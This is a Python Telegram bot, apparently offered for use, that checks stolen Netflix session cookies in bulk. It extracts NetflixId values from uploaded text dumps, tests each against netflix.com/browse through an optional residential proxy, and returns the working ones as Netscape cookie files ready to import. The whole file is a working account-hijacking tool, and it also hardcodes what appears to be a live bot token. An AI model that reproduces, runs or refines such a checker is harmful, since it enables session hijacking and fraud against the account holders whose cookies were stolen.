#!/usr/bin/env python3
# Netflix Bulk Cookie Checker - Partial Netscape Every 10 + Summary
# pip install python-telegram-bot requests

import logging
import re
import asyncio
from io import BytesIO
import requests
from telegram import Update, InputFile
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    MessageHandler,
    filters,
    ContextTypes,
)

# ====================== CONFIG ======================
BOT_TOKEN = "7568021206:AAFrWHEDVLwEAGarZkQJThUlmXP5sGkIKR8"          # ← CHANGE THIS

# Optional residential proxy (very important!)
PROXIES = None
# PROXIES = {"http": "http://user:pass@ip:port", "https": "http://user:pass@ip:port"}

TEST_URL = "https://www.netflix.com/browse"
TIMEOUT = 14
MAX_ACCOUNTS = 1000
PROGRESS_INTERVAL = 10                     # partial file every 10 checks if valid found

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9",
}

CREDIT = "✨ Made by Leonath ✨"

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

# ====================== EXTRACT NetflixId ======================
def extract_netflixid(line: str):
    line = line.strip()
    if not line:
        return None
    # Explicit NetflixId
    match = re.search(r'(?:NetflixId\s*[=:]\s*|"NetflixId":\s*")([v%3D][A-Za-z0-9%._&=-]+?)(?:"|\s|$|;)', line)
    if match:
        return match.group(1).strip()
    # Long ct= pattern
    long_id = re.search(r'(v%3D3%26ct%3D[A-Za-z0-9%._&=-]{100,})', line)
    if long_id:
        return long_id.group(1)
    return None

# ====================== CHECK FUNCTION ======================
def check_cookie_sync(netflix_id: str):
    try:
        s = requests.Session()
        s.headers.update(HEADERS)
        s.cookies.set("NetflixId", netflix_id, domain=".netflix.com")
        if PROXIES:
            s.proxies.update(PROXIES)
        r = s.get(TEST_URL, timeout=TIMEOUT, allow_redirects=True)
        if r.history and any(x in r.url.lower() for x in ["login", "signin", "auth"]):
            return False, "Redirected to login"
        text = r.text.lower()
        if any(x in text for x in ["my list", "continue watching", "manage profiles", "sign out"]):
            return True, "Valid"
        return False, "No indicators"
    except Exception as e:
        return False, f"Err: {str(e)[:60]}"

async def check_cookie(netflix_id: str):
    loop = asyncio.get_running_loop()
    return await loop.run_in_executor(None, check_cookie_sync, netflix_id)

# ====================== PARTIAL NETSCAPE FILE ======================
async def send_partial_netscape(update: Update, valid_nfids, processed, total):
    if not valid_nfids:
        return

    lines = []
    for i, nfid in enumerate(valid_nfids, 1):
        lines.append(f"# Partial valid {i} (up to {processed}/{total})")
        lines.append(f".netflix.com\tTRUE\t/\tFALSE\t0\tNetflixId\t{nfid}\n")

    bio = BytesIO("\n".join(lines).encode("utf-8"))
    bio.name = f"partial_valid_{processed}.txt"

    await update.message.reply_document(
        document=InputFile(bio, filename=f"partial_valid_{processed}.txt"),
        caption=f"Partial Netscape file: **{len(valid_nfids)} valid** (processed {processed}/{total})\n{CREDIT}"
    )

# ====================== START COMMAND ======================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "🌟 **Netflix Cookies Checker** 🌟\n\n"
        "📤 Send .txt file (messy or clean)\n\n"
        "→ Sends partial Netscape file every 10 checks if valid found\n"
        "→ Final complete Netscape file + total count at the end\n\n"
        f"{CREDIT}"
    )

# ====================== FILE HANDLER ======================
async def handle_file(update: Update, context: ContextTypes.DEFAULT_TYPE):
    doc = update.message.document
    if not doc or not doc.file_name.lower().endswith('.txt'):
        await update.message.reply_text("Please upload .txt file only.")
        return

    filename = doc.file_name
    await update.message.reply_text(f"📂 Processing file: {filename}...")

    file = await doc.get_file()
    data = await file.download_as_bytearray()
    content = data.decode("utf-8", errors="ignore")

    lines = [line.strip() for line in content.splitlines() if line.strip()]
    total = len(lines)

    if total == 0:
        await update.message.reply_text("File is empty.")
        return
    if total > MAX_ACCOUNTS:
        await update.message.reply_text(f"Too many lines (> {MAX_ACCOUNTS}).")
        return

    await update.message.reply_text(f"🔍 Checking {total} lines... (partial Netscape every 10 if valid)")

    valid_nfids = []   # only valid NetflixId values
    dead_count = 0

    for idx, line in enumerate(lines, 1):
        nfid = extract_netflixid(line)
        if not nfid:
            dead_count += 1
            continue

        is_valid, _ = await check_cookie(nfid)

        if is_valid:
            valid_nfids.append(nfid)

        else:
            dead_count += 1

        # Progress every 10 lines
        if idx % 10 == 0 or idx == total:
            valid_emoji = "✅" if len(valid_nfids) > 0 else ""
            dead_emoji = "❌" if dead_count > 0 else ""
            await update.message.reply_text(
                f"📊 **Progress**: {idx}/{total}\n"
                f"{valid_emoji} Valid so far: **{len(valid_nfids)}**\n"
                f"{dead_emoji} Dead: **{dead_count}**\n\n"
                f"{CREDIT}"
            )

        # Send partial Netscape file every 10 checks if valid found
        if idx % PROGRESS_INTERVAL == 0 and valid_nfids:
            await send_partial_netscape(update, valid_nfids, idx, total)

    # ─── FINAL SUMMARY & FILE ───
    valid_count = len(valid_nfids)
    dead_count = total - valid_count

    summary = (
        f"🏆 **Finished** 🏆\n\n"
        f"📈 Total lines: **{total}**\n"
        f"✅ Valid cookies: **{valid_count}**\n"
        f"❌ Dead / Invalid: **{dead_count}**\n\n"
        f"{'🎉 Nice!' if valid_count > 0 else '😔 None found.'}\n\n"
        f"{CREDIT}"
    )

    if valid_count == 0:
        await update.message.reply_text(summary)
        return

    # Final pure Netscape file
    netscape_lines = []
    for i, nfid in enumerate(valid_nfids, 1):
        netscape_lines.append(f"# VALID {i} / {total}")
        netscape_lines.append(f".netflix.com\tTRUE\t/\tFALSE\t0\tNetflixId\t{nfid}\n")

    bio = BytesIO("\n".join(netscape_lines).encode("utf-8"))
    bio.name = "valid_cookies.txt"

    await update.message.reply_document(
        document=InputFile(bio, filename="valid_cookies.txt"),
        caption=summary + "\n\n📄 Final Netscape file with all valid cookies."
    )

async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    logger.error(f"Error: {context.error}")

# ====================== MAIN ======================
def main():
    app = ApplicationBuilder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_file))
    print("Netflix Cookies Checker - Partial Netscape every 10 - Started...")
    app.run_polling()

if __name__ == "__main__":
    main()